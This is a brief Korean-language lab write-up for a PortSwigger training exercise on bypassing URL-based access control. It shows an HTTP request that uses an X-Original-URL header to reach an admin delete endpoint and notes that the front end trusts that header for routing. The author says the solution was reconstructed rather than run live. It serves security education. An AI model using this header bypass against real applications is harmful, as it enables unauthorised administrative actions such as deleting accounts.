# 우회할 수 있는 URL 기반 접근 통제

- 원문: [Lab](https://portswigger.net/web-security/access-control/lab-url-based-access-control-can-be-circumvented)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

URL 기반 접근 통제를 우회.

## 풀이

프론트가 경로로 /admin을 막으면 헤더로 우회.

```
GET / HTTP/1.1
X-Original-URL: /admin/delete?username=carlos
```

## 포인트

- 프론트가 X-Original-URL을 신뢰해 라우팅하는 결함.
